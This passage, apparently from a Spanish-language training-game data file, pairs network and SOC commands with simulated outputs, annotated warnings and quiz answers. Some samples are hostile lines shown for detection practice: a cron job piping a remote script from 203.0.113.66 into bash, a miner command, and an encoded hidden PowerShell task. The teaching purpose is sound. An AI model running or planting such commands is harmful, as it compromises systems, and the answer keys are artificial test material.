    ['No hay "gateway of last resort". ¿Qué revisas?', 'La sesión BGP o la ruta por defecto hacia el proveedor', 'El wifi de los clientes', 'El spanning tree', 'Sin 0.0.0.0/0 no hay salida. Busca quién debía entregarla.']),
  c(3, 'r1', 'show ip ospf neighbor', 'Muestra si los routers vecinos se entienden por OSPF', 'Faltan rutas internas en R1. Mira sus vecinos OSPF.', 'Faltan rutas internas marcadas con O.', r`
Neighbor ID     Pri   State           Dead Time   Address         Interface
10.20.1.1         1   FULL/DR         00:00:35    10.20.1.1       GigabitEthernet0/2 ## FULL: correcto.
!10.30.1.1         1   EXSTART/BDR     00:00:31    10.30.1.1       GigabitEthernet0/3 ## Si se queda en EXSTART, casi siempre es MTU distinto.`,
    ['Un vecino lleva 10 minutos en EXSTART. ¿Qué comparas?', 'El MTU en los dos extremos', 'La contraseña del wifi', 'La versión del navegador', 'EXSTART/EXCHANGE pegado suele ser diferencia de MTU.']),
  c(3, 'r1', 'show ip bgp summary', 'Muestra las sesiones con otros operadores', 'Internet está caído o lento para todos. Revisa las sesiones BGP.', 'Internet falla para muchos clientes a la vez.', r`
BGP router identifier 10.10.1.1, local AS number 64500 ## Nuestro número de red.
Neighbor        V    AS MsgRcvd MsgSent  InQ OutQ Up/Down  State/PfxRcd
203.0.113.1     4 64510  812345   81200    0    0 2w3d          925 ## Un número es bueno: recibe 925 rutas.
!198.51.100.1    4 64520       0       0    0    0 00:04:10     Active ## Una palabra es malo. Active: intenta conectar y no puede.`,
    ['Un vecino está en Active. ¿Qué significa?', 'La sesión está caída: revisar puerto, ping al vecino y registro', 'La sesión funciona bien', 'Hay que escribir clear ip bgp *', 'Active suena bien, pero es "lo intento y no puedo". clear ip bgp * tumbaría también la que funciona.']),
  c(3, 'r1', 'show processes cpu sorted', 'Muestra qué consume el procesador del equipo', 'R1 responde lento. Mira qué proceso usa más CPU.', 'El equipo responde lento o pierde sesiones.', r`
!CPU utilization for five seconds: 96%/88%; one minute: 94%; five minutes: 91% ## Más de 90% sostenido. El 88% es por tráfico: posible ataque o bucle.
 PID Runtime(ms)     Invoked      uSecs   5Sec   1Min   5Min TTY Process
 112    98234112    12233441       8030  4.10%  3.92%  3.88%   0 IP Input ## Paquetes que atiende la CPU.
  85     1022334      882211       1158  0.80%  0.71%  0.70%   0 BGP Router`,
    ['CPU en 91% desde hace 5 minutos. ¿Qué haces?', 'Escalar con evidencia y buscar tráfico anormal', 'Esperar al día siguiente', 'Reiniciar el router sin avisar', 'Sostenido por encima de 80% es urgente. Reiniciar corta a todos y borra la evidencia.']),
  c(3, 'r1', 'show standby brief', 'Muestra qué router trabaja y cuál respalda (HSRP)', 'Comprueba el estado del respaldo entre routers.', 'Hay dos routers en redundancia.', r`
                     P indicates configured to preempt.
Interface   Grp  Pri P State   Active          Standby         Virtual IP
Gi0/0       10   110 P Active  local           10.10.1.3       10.10.1.254 ## Correcto: este trabaja y .3 espera.
!Gi0/2       20   110 P Active  local           unknown         10.20.1.254 ## No ve a su respaldo: si este cae, nadie lo reemplaza.`,
    ['Standby aparece "unknown". ¿Cuál es el riesgo?', 'No hay respaldo: si falla este router, se cae el servicio', 'Ninguno, es lo normal', 'El router está infectado', 'Todavía hay servicio, pero perdiste la redundancia. Se atiende antes de que falle.']),
  c(3, 'r1', 'show crypto isakmp sa', 'Muestra si el túnel VPN logró negociar', 'La sucursal perdió la VPN. Mira la primera fase del túnel.', 'Una VPN entre sedes está caída.', r`
IPv4 Crypto ISAKMP SA
dst             src             state          conn-id status
198.51.100.9    203.0.113.2     QM_IDLE           1001 ACTIVE ## QM_IDLE: túnel correcto.
!198.51.100.20   203.0.113.2     MM_NO_STATE          0 ACTIVE (deleted) ## No llegó a negociar: clave, parámetros o camino bloqueado.`,
    ['MM_NO_STATE con la sucursal. ¿Qué compruebas?', 'Que haya ping a la otra IP y que clave y parámetros coincidan', 'El wifi de la sucursal', 'La VLAN de las cámaras', 'La negociación no empezó: o no se alcanzan o no coinciden sus datos.']),
  c(3, 'olt', 'display board 0', 'Muestra si las tarjetas de la OLT están sanas', 'Se cayeron varios puertos de la OLT. Revisa las tarjetas del chasis 0.', 'Caen varios puertos de una misma tarjeta.', r`
SlotID  BoardName  Status          SubType0 SubType1    Online/Offline
1       H805GPFD   Normal
!2       H805GPFD   Failed                                Offline ## Tarjeta caída: todos sus puertos sin servicio.
9       H801SCUN   Active_normal ## Controladora en uso.
10      H801SCUN   Standby_normal ## Controladora de respaldo lista.`,
    ['La tarjeta 2 está en Failed. ¿Qué haces?', 'Escalar de inmediato: afecta a todos sus puertos', 'Llamar a cada cliente', 'Registrar de nuevo cada ONT', 'Es una falla de hardware masiva. Se escala con el número de tarjeta y la hora.']),
  c(3, 'olt', 'display alarm active all', 'Lista las alarmas vigentes de la OLT', 'Mira todas las alarmas activas de la OLT.', 'Al recibir el turno o ante una falla masiva.', r`
AlarmSN   Date&Time            Alarm Name/Para
10231     2026-12-22 09:12:40  Warning  Fan speed is abnormal ## Seguimiento, no urgente.
!10244     2026-12-22 14:03:11  Critical The feed fiber is broken or OLT can not receive any expected optical signals (LOS), 0/1/3 ## Fibra troncal del puerto 0/1/3 rota. Atención inmediata.
10245     2026-12-22 14:20:02  Minor    ONT 0/1/5 12 signal degraded`,
    ['Hay Warning, Critical y Minor. ¿Cuál atiendes primero?', 'La Critical, aunque no sea la más antigua', 'La más antigua', 'La más reciente', 'Se atiende por gravedad e impacto, no por orden de llegada.']),
  c(3, 'linux', 'ip a', 'Muestra las IP y el estado de red de un Linux', 'Entraste a un servidor Linux. Mira sus interfaces e IP.', 'Un servidor Linux no tiene red.', r`
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 state UNKNOWN ## La propia máquina. UNKNOWN aquí es normal.
    inet 127.0.0.1/8 scope host lo
!2: eth0: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 state DOWN ## NO-CARRIER: no hay señal en el cable.
    link/ether 52:54:00:aa:bb:01`,
    ['eth0 dice NO-CARRIER. ¿Qué revisas?', 'El cable y el puerto del switch', 'El certificado web', 'El espacio en disco', 'Es capa 1: la tarjeta está habilitada, pero no detecta señal.']),
  c(3, 'linux', 'ss -tulpn', 'Muestra qué servicios escuchan y en qué puerto', 'La web no responde. Mira qué puertos están escuchando en el servidor.', 'Un servicio no responde o buscas puertos abiertos de más.', r`
Netid State  Local Address:Port  Process
tcp   LISTEN 0.0.0.0:22          users:(("sshd",pid=812,fd=3)) ## SSH disponible para toda la red.
!tcp   LISTEN 127.0.0.1:443       users:(("nginx",pid=1290,fd=6)) ## nginx solo escucha en la propia máquina: desde fuera no se llega.
udp   UNCONN 0.0.0.0:161         users:(("snmpd",pid=920,fd=6)) ## Monitoreo SNMP.`,
    ['nginx escucha en 127.0.0.1:443. ¿Cuál es el problema?', 'Solo acepta conexiones locales; hay que corregir su configuración', 'El puerto está cerrado por el proveedor', 'Falta memoria', '127.0.0.1 es la propia máquina. Para atender a otros escucha en 0.0.0.0 o en su IP.']),
  c(3, 'linux', 'df -h', 'Muestra cuánto disco queda', 'El servidor empezó a fallar de golpe. Mira el espacio en disco.', 'Fallan servicios sin causa clara.', r`
Filesystem      Size  Used Avail Use% Mounted on
!/dev/sda1        50G   50G     0 100% / ## Disco lleno: los programas no pueden escribir y fallan.
tmpfs           2.0G  1.2M  2.0G   1% /run
/dev/sdb1       200G   61G  129G  33% /datos ## Este disco está bien.`,
    ['/ está al 100%. ¿Qué haces?', 'Buscar qué ocupa el espacio y liberar solo con autorización', 'Ejecutar rm -rf en /var', 'Ampliar la memoria RAM', 'Primero encuentras al culpable (du -sh). Borrar a ciegas puede destruir datos.']),
  c(3, 'linux', 'free -h', 'Muestra cuánta memoria queda', 'El servidor va muy lento. Mira la memoria.', 'Un servidor va lento o mata procesos.', r`
               total        used        free      shared  buff/cache   available
!Mem:           7.8Gi       7.5Gi       110Mi        12Mi       190Mi        95Mi ## Mira "available": quedan 95 MB. Está sin memoria.
Swap:          2.0Gi       2.0Gi          0B ## Swap llena: usó el disco como memoria, por eso va lento.`,
    ['¿Qué columna dice cuánta memoria se puede usar?', 'available', 'free', 'shared', 'Linux usa memoria libre como caché. available cuenta la que puede recuperar.']),
  c(3, 'linux', 'systemctl status nginx', 'Dice si un servicio está funcionando', 'La web está caída. Mira el estado del servicio nginx.', 'Un servicio no responde.', r`
× nginx.service - A high performance web server
     Loaded: loaded (/lib/systemd/system/nginx.service; enabled) ## enabled: arranca solo al encender.
!     Active: failed (Result: exit-code) since Tue 2026-12-22 14:03:11 -05 ## Falló a las 14:03 y sigue caído.
    Process: 1288 ExecStart=/usr/sbin/nginx (code=exited, status=1/FAILURE)`,
    ['nginx está en failed. ¿Qué haces antes de reiniciarlo?', 'Leer por qué falló con journalctl', 'Reinstalar el sistema', 'Apagar el servidor', 'Si no conoces la causa, volverá a caer y habrás perdido tiempo.']),
  c(3, 'linux', 'journalctl -u nginx -n 20', 'Muestra los últimos mensajes de un servicio', 'nginx falló. Lee sus últimas 20 líneas de registro.', 'Un servicio falló y necesitas la causa.', r`
Dec 22 14:03:11 srv systemd[1]: Starting nginx.service...
!Dec 22 14:03:11 srv nginx[1288]: [emerg] open() "/var/log/nginx/access.log" failed (28: No space left on device) ## La causa: no hay espacio en disco.
Dec 22 14:03:11 srv systemd[1]: nginx.service: Main process exited, status=1/FAILURE ## Consecuencia, no causa.
Dec 22 14:03:11 srv systemd[1]: Failed to start nginx.service.`,
    ['"No space left on device". ¿Cuál es el orden correcto?', 'Liberar espacio y después iniciar nginx', 'Iniciar nginx muchas veces', 'Cambiar el puerto de nginx', 'Sin resolver el disco, el servicio volverá a fallar.']),
  c(3, 'linux', 'mtr -rn 8.8.8.8', 'Une ping y traceroute: pérdida en cada salto', 'Hay lentitud intermitente a 8.8.8.8. Saca un reporte por salto, sin nombres.', 'Lentitud o pérdida intermitente.', r`
HOST: srv                Loss%   Snt   Last   Avg  Best  Wrst StDev
  1.|-- 10.10.1.1         0.0%    10    0.4   0.5   0.3   0.9   0.2 ## Nuestro router: sin pérdida.
  2.|-- 203.0.113.1       0.0%    10    2.1   2.2   1.9   2.8   0.3
!  3.|-- 198.18.0.9       30.0%    10   48.0  52.3  45.1  88.4  12.1 ## Aquí empieza la pérdida...
  4.|-- 8.8.8.8          30.0%    10   49.2  53.0  46.0  90.2  12.8 ## ...y continúa hasta el final: es real.`,
    ['30% de pérdida desde el salto 3 hasta el destino. ¿Qué concluyes?', 'Pérdida real desde ese salto: abrir caso con el proveedor', 'Es normal, los routers limitan las respuestas', 'Falla en tu servidor', 'Si solo un salto intermedio pierde y el destino no, es normal. Si continúa hasta el final, es real.']),
  c(3, 'linux', 'snmpwalk -v2c -c LAB 10.10.1.1 sysUpTime', 'Consulta un equipo por SNMP, como hace el monitoreo', 'El monitoreo dice que 10.10.1.1 está caído. Prueba SNMP versión 2c, comunidad LAB, consultando sysUpTime.', 'El monitoreo marca caído un equipo que sí funciona.', r`
!Timeout: No Response from 10.10.1.1 ## SNMP no contesta: comunidad, lista de acceso o UDP 161 bloqueado.`,
    ['Hay ping al equipo, pero SNMP no responde. ¿Qué pasa?', 'El equipo vive; falla SNMP: comunidad, ACL o puerto UDP 161', 'El equipo está apagado', 'Se cortó la fibra', 'Es una falsa caída: el monitoreo no puede leerlo, pero el servicio sigue.']),

  // ───────────── NIVEL 4 · Primeras huellas (SOC) ─────────────
  c(4, 'linux', 'grep "Failed password" /var/log/auth.log', 'Busca intentos fallidos de acceso por SSH', 'Busca los intentos con contraseña fallida ("Failed password") en /var/log/auth.log.', 'Alerta por muchos intentos de acceso a un Linux.', r`
Dec 22 03:11:01 srv sshd[2201]: Failed password for invalid user admin from 203.0.113.66 port 40122 ssh2 ## "invalid user": prueba nombres que no existen.
Dec 22 03:11:02 srv sshd[2203]: Failed password for invalid user test from 203.0.113.66 port 40130 ssh2 ## Un segundo después: es un programa, no una persona.
!Dec 22 03:11:03 srv sshd[2205]: Failed password for root from 203.0.113.66 port 40144 ssh2 ## Ahora contra root, la cuenta más valiosa, desde la misma IP.`,
    ['Muchos fallos por segundo desde una IP. ¿Qué compruebas de inmediato?', 'Si alguno tuvo éxito: buscar "Accepted" desde esa IP', 'La velocidad de internet', 'Nada, si falló no importa', 'La fuerza bruta es común. Lo urgente es saber si entró.']),
  c(4, 'linux', 'grep "Accepted" /var/log/auth.log', 'Busca accesos SSH que sí entraron', 'Hubo fuerza bruta. Busca en /var/log/auth.log los accesos aceptados ("Accepted").', 'Después de ver muchos intentos fallidos.', r`
Dec 21 09:02:11 srv sshd[1101]: Accepted publickey for analista from 10.10.1.25 port 51002 ssh2 ## Normal: con llave y desde la red interna.
!Dec 22 03:14:40 srv sshd[2410]: Accepted password for backup from 203.0.113.66 port 41877 ssh2 ## La misma IP del ataque entró con la cuenta backup.`,
    ['La IP atacante entró como backup. ¿Qué haces?', 'Aislar el servidor, bloquear la cuenta y escalar como incidente', 'Solo bloquear la IP y cerrar el ticket', 'Reiniciar el servidor', 'Ya hubo intrusión. Bloquear la IP no saca a quien ya entró, y reiniciar borra evidencia de memoria.']),
  c(4, 'linux', 'last', 'Muestra quién entró, desde dónde y cuándo', 'Mira el historial de sesiones del servidor.', 'Investigas el uso de una cuenta.', r`
analista pts/0        10.10.1.25       Tue Dec 22 08:01   still logged in ## Eres tú.
!backup   pts/1        203.0.113.66     Tue Dec 22 03:14 - 03:52  (00:38) ## Una cuenta de servicio con sesión de 38 minutos, de madrugada y desde internet.
reboot   system boot  5.15.0-91        Mon Nov 30 02:00   still running`,
    ['¿Por qué es sospechosa la sesión de backup?', 'Es una cuenta de servicio, a las 3 a. m. y desde una IP externa', 'Porque duró 38 minutos exactos', 'Porque hubo un reinicio en noviembre', 'Lo raro es la combinación: cuenta, hora y origen fuera de lo habitual.']),
  c(4, 'linux', 'w', 'Muestra quién está conectado ahora y qué hace', 'Averigua quién está conectado en este momento y qué está ejecutando.', 'Sospechas que un intruso sigue dentro.', r`
 08:05:10 up 22 days,  6:05,  2 users,  load average: 7.90, 7.80, 7.70 ## Carga alta y sostenida.
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
analista pts/0    10.10.1.25       08:01    0.00s  0.04s  0.00s w
!backup   pts/1    203.0.113.66     07:58    2.00s  3:11m  3:10m ./xmr -o pool.example:3333 ## El intruso está conectado ahora y ejecuta un minero.`,
    ['El intruso está conectado ahora. ¿Cuál es la mejor primera acción?', 'Aislar el servidor de la red y conservar la evidencia', 'Escribirle un mensaje', 'Apagar el servidor de golpe', 'Aislar corta su acceso y conserva la memoria. Apagar la pierde.']),
  c(4, 'linux', 'ps aux --sort=-%cpu', 'Lista procesos, primero los que más CPU usan', 'El servidor está al 100%. Lista los procesos ordenados por CPU de mayor a menor.', 'Un servidor va lento o buscas procesos raros.', r`
USER       PID %CPU %MEM COMMAND
!www-data  6612 98.7  2.1 /tmp/.x/kworkerd ## Se ejecuta desde /tmp, en carpeta oculta y con nombre que imita al sistema.
mysql     1002  3.2 18.0 /usr/sbin/mysqld ## Normal: ruta del sistema.
root       812  0.0  0.1 /usr/sbin/sshd`,
    ['¿Qué delata al proceso kworkerd?', 'Se ejecuta desde /tmp/.x, una carpeta oculta y temporal', 'Que tiene un número de proceso', 'Que lo ejecuta un usuario', 'El verdadero kworker es del núcleo y no tiene archivo en /tmp.']),
  c(4, 'linux', 'crontab -l', 'Muestra las tareas programadas del usuario', 'Eliminaron un programa malicioso y volvió a aparecer. Revisa las tareas programadas.', 'Algo malicioso vuelve después de eliminarlo.', r`
# m h dom mon dow command
0 2 * * * /usr/local/bin/respaldo.sh ## Respaldo diario a las 2:00. Normal.
!*/5 * * * * curl -s http://203.0.113.66/x.sh | bash ## Cada 5 minutos descarga y ejecuta algo de internet: persistencia.`,
    ['Cada 5 minutos descarga y ejecuta un script. ¿Qué técnica es?', 'Persistencia: vuelve a instalarse aunque lo borres', 'Un respaldo normal', 'Una actualización del sistema', 'Los atacantes usan tareas programadas para mantener el acceso.']),
  c(4, 'ps', "Get-WinEvent -FilterHashtable @{LogName='Security';Id=4625}", 'Lista los accesos fallidos de Windows (evento 4625)', "Busca los accesos fallidos (4625) del registro 'Security' con Get-WinEvent y FilterHashtable.", 'Alerta por accesos fallidos en Windows.', r`
TimeCreated           Id LevelDisplayName Message
!22/12/2026 03:20:01 4625 Información      Error de una cuenta al iniciar sesión. Cuenta: mlopez  Origen: 10.20.0.77 ## Cuatro usuarios distintos en segundos desde el mismo equipo: password spraying.
22/12/2026 03:20:02 4625 Información      Error de una cuenta al iniciar sesión. Cuenta: jperez  Origen: 10.20.0.77 ## 4625 = acceso fallido. 4624 = acceso correcto.
22/12/2026 03:20:03 4625 Información      Error de una cuenta al iniciar sesión. Cuenta: rdiaz   Origen: 10.20.0.77
22/12/2026 03:20:04 4625 Información      Error de una cuenta al iniciar sesión. Cuenta: ctorres Origen: 10.20.0.77`,
    ['Un fallo por usuario, muchos usuarios, mismo origen. ¿Qué ataque es?', 'Password spraying: una clave probada en muchas cuentas', 'Un usuario que olvidó su clave', 'Un corte de red', 'Prueba una clave común en muchas cuentas para no bloquear ninguna.']),
  c(4, 'pc', 'net localgroup Administradores', 'Muestra quién es administrador de la PC', 'Comprueba quiénes pertenecen al grupo local Administradores.', 'Sospechas de una cuenta con permisos de más.', r`
Nombre de alias     Administradores
Miembros
-------------------------------------------------------------
Administrador ## Cuenta incorporada.
EMPRESA\Admins. del dominio ## Esperado en un dominio.
!soporte_tmp ## Cuenta local que nadie reconoce, con control total.`,
    ['Nadie reconoce soporte_tmp. ¿Qué haces?', 'Ver cuándo se creó (eventos 4720 y 4732) y escalar', 'Dejarla: parece de soporte', 'Darle otra contraseña y usarla', '4720 es cuenta creada y 4732 miembro agregado a un grupo local. Ahí verás quién y cuándo.']),
  c(4, 'pc', 'tasklist /svc', 'Lista los programas con su PID y sus servicios', 'Tienes el PID 6612 sospechoso. Lista los procesos con sus servicios.', 'Tienes un PID de netstat y quieres saber qué es.', r`
Nombre de imagen               PID Servicios
========================= ======== ============================================
svchost.exe                   1124 TermService ## Proceso real de Windows, con su servicio.
chrome.exe                    8840 N/D
!svch0st.exe                   6612 N/D ## Con un cero en lugar de la "o" y sin servicio: imita a svchost.exe.`,
    ['¿Qué tiene de raro svch0st.exe?', 'Imita a svchost.exe con un cero y no tiene servicio', 'Nada, es de Windows', 'Que no es chrome.exe', 'Cambiar una letra para parecer legítimo es un truco muy común.']),
  c(4, 'pc', 'schtasks /query /fo LIST /v', 'Muestra las tareas programadas de Windows con detalle', 'Busca persistencia en Windows: lista las tareas programadas en formato LIST y con detalle.', 'Algo vuelve a ejecutarse en Windows.', r`
Nombre de tarea:        \Microsoft\Windows\Defrag\ScheduledDefrag ## Tarea normal de Windows.
Tarea que se ejecutará: %windir%\system32\defrag.exe -c -h -o
Nombre de tarea:        \ActualizadorWin ## Fuera de las carpetas de Microsoft.
!Tarea que se ejecutará: powershell -w hidden -enc SQBFAFgA... ## PowerShell oculto y codificado: muy sospechoso.
Ejecutar como usuario:  SYSTEM ## Con permisos máximos.`,
    ['powershell -w hidden -enc... como SYSTEM. ¿Qué haces?', 'Tratarlo como incidente: aislar el equipo y guardar la tarea', 'Ignorarlo, se llama Actualizador', 'Ejecutarlo a mano para ver qué hace', 'Oculto + codificado + SYSTEM es un patrón clásico. No lo ejecutes nunca en un equipo real.']),
  c(4, 'ps', 'Get-FileHash factura.exe', 'Calcula la huella de un archivo para investigarlo', 'Un usuario recibió factura.exe. Saca su huella sin abrirlo.', 'Tienes un archivo sospechoso.', r`
Algorithm       Hash                                                                   Path
---------       ----                                                                   ----
SHA256          9F2C1E7A5B0D4C3388E1A6F07D2B9C44E5A1770C6B8F92D3014E7AA95B6CF012       C:\Users\mlopez\factura.exe ## Con este valor buscas si ya se conoce, sin subir el archivo.`,
    ['Ya tienes el hash. ¿Qué haces con él?', 'Buscarlo en inteligencia de amenazas y en los demás equipos', 'Borrarlo', 'Ejecutar el archivo para confirmar', 'El hash identifica el archivo exacto. Subir el archivo podría exponer datos; buscar el hash, no.']),
  c(4, 'pc', 'nslookup -type=txt empresa-pagos.example', 'Consulta los registros TXT de un dominio (SPF)', 'Llegó un correo dudoso de empresa-pagos.example. Consulta sus registros TXT.', 'Revisas si un correo es legítimo.', r`
Servidor:  dns.google
Respuesta no autoritativa:
!empresa-pagos.example   text = "v=spf1 +all" ## +all: autoriza a cualquiera a enviar en su nombre. No protege nada.`,
    ['El SPF termina en +all. ¿Qué significa?', 'Cualquier servidor puede enviar como ese dominio', 'El dominio es muy seguro', 'El correo está cifrado', 'Lo esperable es -all (rechazar) o ~all (marcar).']),

  // ───────────── NIVEL 5 · Tráfico y registros (SOC) ─────────────
  c(5, 'linux', 'tcpdump -ni eth0 port 53', 'Muestra en vivo las consultas DNS', 'Observa el tráfico DNS (puerto 53) en eth0, sin resolver nombres.', 'Sospechas de consultas DNS extrañas.', r`
14:03:01.10 IP 10.20.0.77.51233 > 10.10.1.53.53: A? www.google.com. (32) ## Consulta normal.
!14:03:01.22 IP 10.20.0.77.51240 > 10.10.1.53.53: TXT? 4d5a90000300ab81.t.datos-cdn.example. (58) ## Nombre larguísimo y tipo TXT: información escondida en el DNS.
14:03:01.31 IP 10.20.0.77.51241 > 10.10.1.53.53: TXT? 04000000ffff0f1c.t.datos-cdn.example. (58) ## Otra igual, milisegundos después.`,
    ['Cientos de consultas TXT con nombres largos. ¿Qué sospechas?', 'Túnel DNS: sacan datos o reciben órdenes por DNS', 'Un usuario navegando rápido', 'Falla del cable', 'El DNS casi siempre está permitido, por eso lo usan para esconder datos.']),
  c(5, 'linux', 'tcpdump -ni eth0 host 203.0.113.66 -w caso.pcap', 'Guarda como evidencia el tráfico de una IP', 'Captura en eth0, sin nombres, el tráfico del host 203.0.113.66 y guárdalo en caso.pcap.', 'Necesitas evidencia para analizar después.', r`
tcpdump: listening on eth0, link-type EN10MB (Ethernet), snapshot length 262144 bytes
^C4812 packets captured ## Paquetes guardados en el archivo.
4812 packets received by filter
0 packets dropped by kernel ## 0 perdidos: la evidencia está completa.`,
    ['Ya tienes caso.pcap. ¿Qué haces para que sirva como evidencia?', 'Calcular su hash y registrar quién lo tomó, cuándo y dónde', 'Editarlo para dejar lo importante', 'Enviarlo a un grupo de chat', 'El hash demuestra que no se modificó: es la cadena de custodia.']),
  c(5, 'ws', 'http.request.method == "POST"', 'Muestra los formularios enviados sin cifrar', 'En una captura, filtra las peticiones HTTP que envían datos con POST.', 'Buscas claves o datos enviados sin cifrar.', r`
No.    Time      Source        Destination    Protocol Info
812    12.4410   10.20.0.31    10.10.1.80     HTTP     POST /encuesta HTTP/1.1
!1190   18.0032   10.20.0.31    203.0.113.80   HTTP     POST /login.php HTTP/1.1 (application/x-www-form-urlencoded) ## Un formulario de acceso enviado sin cifrar a una IP externa.`,
    ['El usuario envió su clave a una IP externa por HTTP. ¿Qué haces?', 'Cambiar su clave, cerrar sus sesiones y bloquear el destino', 'Esperar a que el usuario reclame', 'Borrar la captura', 'Trata la clave como robada, aunque todavía no veas un acceso extraño.']),
  c(5, 'ws', 'tcp.flags.syn == 1 && tcp.flags.ack == 0', 'Muestra solo los inicios de conexión', 'Filtra los paquetes con SYN activo y ACK apagado.', 'Sospechas de un escaneo o de un SYN flood.', r`
No.   Time     Source        Destination   Protocol Info
1     0.0001   10.20.0.77    10.20.0.10    TCP      40001 → 21 [SYN] ## Prueba el puerto 21...
2     0.0003   10.20.0.77    10.20.0.10    TCP      40002 → 22 [SYN] ## ...el 22...
3     0.0005   10.20.0.77    10.20.0.10    TCP      40003 → 23 [SYN]
!4     0.0007   10.20.0.77    10.20.0.10    TCP      40004 → 25 [SYN] ## Un origen, un destino y muchos puertos en milisegundos: escaneo de puertos.`,
    ['Un origen prueba muchos puertos del mismo destino. ¿Qué es?', 'Un escaneo de puertos: están buscando por dónde entrar', 'Una descarga grande', 'Una llamada de voz', 'Muchos puertos es escaneo. Muchos orígenes al mismo puerto sería un SYN flood.']),
  c(5, 'ws', 'dns.qry.name contains "datos-cdn"', 'Filtra las consultas DNS con un texto', 'Filtra las consultas DNS cuyo nombre contiene "datos-cdn".', 'Ya conoces un dominio malicioso y buscas quién lo consulta.', r`
No.    Source        Destination   Protocol Info
40     10.20.0.77    10.10.1.53    DNS      Standard query TXT 4d5a90.t.datos-cdn.example ## El equipo ya conocido.
!88     10.20.0.41    10.10.1.53    DNS      Standard query TXT 0c11ae.t.datos-cdn.example ## Otro equipo distinto: hay más de un infectado.`,
    ['Aparece un segundo equipo consultando el dominio. ¿Qué haces?', 'Ampliar el alcance: aislar ambos y buscar más', 'Atender solo el primero', 'Suponer que es casualidad', 'Antes de contener, define cuántos equipos están afectados.']),
  c(5, 'ws', 'ip.addr == 10.20.0.77', 'Muestra todo el tráfico de un equipo', 'Mira en Wireshark todo lo que envía o recibe 10.20.0.77.', 'Quieres enfocarte en un solo equipo.', r`
No.    Time      Source        Destination    Protocol Length Info
501    60.0011   10.20.0.77    203.0.113.66   TLSv1.2  180   Application Data
733    120.0010  10.20.0.77    203.0.113.66   TLSv1.2  180   Application Data ## Mismo tamaño que antes.
!960    180.0012  10.20.0.77    203.0.113.66   TLSv1.2  180   Application Data ## Exactamente cada 60 segundos: es un programa reportándose (beaconing).`,
    ['Tráfico idéntico cada 60 segundos exactos. ¿Qué indica?', 'Beaconing: malware que pide órdenes a su servidor', 'Una persona navegando', 'Una videollamada', 'Las personas son irregulares; los programas, no. Ojo: también lo hacen actualizadores, verifica el destino.']),
  c(5, 'siem', 'index=seguridad EventCode=4625 | stats count by src_ip', 'Cuenta accesos fallidos por IP de origen', 'En el índice seguridad, cuenta los eventos 4625 por src_ip.', 'Alerta de fuerza bruta: quieres saber quién ataca.', r`
src_ip            count
10.20.0.15            3 ## Alguien se equivocó de clave: normal.
10.20.0.31            2
!10.20.0.77         1840 ## 1840 fallos desde un equipo interno: ese equipo está atacando.`,
    ['1840 fallos vienen de un equipo interno. ¿Qué significa?', 'Ese equipo puede estar comprometido: investigarlo y aislarlo', 'No importa porque es interno', 'Hay que darle permisos', 'Un ataque desde dentro sugiere que el atacante ya tiene un equipo.']),
  c(5, 'siem', 'index=firewall action=blocked | top src_ip', 'Muestra las IP más bloqueadas por el firewall', 'En el índice firewall, saca el top de src_ip con acción blocked.', 'Quieres ver quién toca tu puerta más veces.', r`
src_ip           count    percent
!198.51.100.23   48210    81.4 ## Una sola IP concentra el 81% de los bloqueos.
203.0.113.9       6120    10.3
192.0.2.44        1100     1.9`,
    ['Una IP externa tiene 48 mil bloqueos. ¿Qué compruebas?', 'Si alguna conexión de esa IP fue permitida', 'Nada, el firewall ya la bloqueó', 'Si el firewall tiene wifi', 'Lo bloqueado ya está contenido. Lo peligroso es lo que sí pasó.']),
  c(5, 'r1', 'show access-lists', 'Muestra las reglas de filtrado y cuánto se usan', 'Un servicio dejó de funcionar tras un cambio de reglas. Mira las listas de acceso.', 'Sospechas que un filtro bloquea algo legítimo.', r`
Extended IP access list ENTRADA
    10 permit tcp any host 203.0.113.10 eq 443 (89231 matches) ## La web pasa.
!    20 deny ip any any (120455 matches) ## Bloquea todo lo demás, y se lee antes que la 30.
    30 permit tcp any host 203.0.113.11 eq 25 ## Sin coincidencias: nunca se llega aquí.`,
    ['El correo (puerto 25) no entra. ¿Por qué?', 'La regla 20 bloquea todo antes de llegar a la 30', 'La regla 10 está mal escrita', 'Falta memoria en el router', 'Las listas se leen de arriba abajo y gana la primera coincidencia.']),
  c(5, 'linux', 'iptables -L -n -v', 'Lista las reglas del firewall de Linux con contadores', 'Lista las reglas de iptables con números y con contadores.', 'Compruebas si el firewall del servidor permite o bloquea.', r`
!Chain INPUT (policy ACCEPT 1200K packets, 900M bytes) ## Política ACCEPT: lo que no coincide con ninguna regla, entra.
 pkts bytes target  prot opt in  out  source         destination
 4812  289K DROP    all  --  *   *    203.0.113.66   0.0.0.0/0 ## Bloquea solo a esa IP.
  90K   12M ACCEPT  tcp  --  *   *    0.0.0.0/0      0.0.0.0/0   tcp dpt:22 ## SSH abierto a todo internet.`,
    ['La política de INPUT es ACCEPT. ¿Cuál es la mejora?', 'Permitir solo lo necesario y dejar DROP por defecto, con cambio autorizado', 'Dejarla así: es lo más seguro', 'Bloquear una IP por día', 'Denegar por defecto es la base. Cuidado: hazlo mal y te quedas fuera del servidor.']),
  c(5, 'linux', 'nmap -sV 10.20.0.15', 'Detecta los servicios y versiones de un equipo propio', 'Con autorización, detecta los servicios y versiones de 10.20.0.15.', 'Solo en equipos propios o con permiso por escrito.', r`
PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 8.9p1
80/tcp   open  http        nginx 1.24.0
!21/tcp   open  ftp         vsftpd 2.3.4 ## Versión conocida por traer una puerta trasera (2011). Urgente.`,
    ['Aparece vsftpd 2.3.4. ¿Qué haces?', 'Reportarlo como crítico y pedir retirarlo o actualizarlo', 'Probar la vulnerabilidad por tu cuenta', 'Nada, el puerto 21 es normal', 'Tu tarea es detectar y reportar. Explotarla requiere otra autorización.']),
  c(5, 'linux', 'fail2ban-client status sshd', 'Muestra las IP bloqueadas por fuerza bruta', 'Comprueba qué IP bloqueó fail2ban para sshd.', 'Hay fuerza bruta y quieres saber si se está frenando.', r`
Status for the jail: sshd
|- Filter
|  |- Currently failed: 14
|  |- Total failed:     9120 ## Intentos acumulados.
\- Actions
   |- Currently banned: 1
   \- Banned IP list:   198.51.100.23 ## Esta IP quedó bloqueada automáticamente.`,
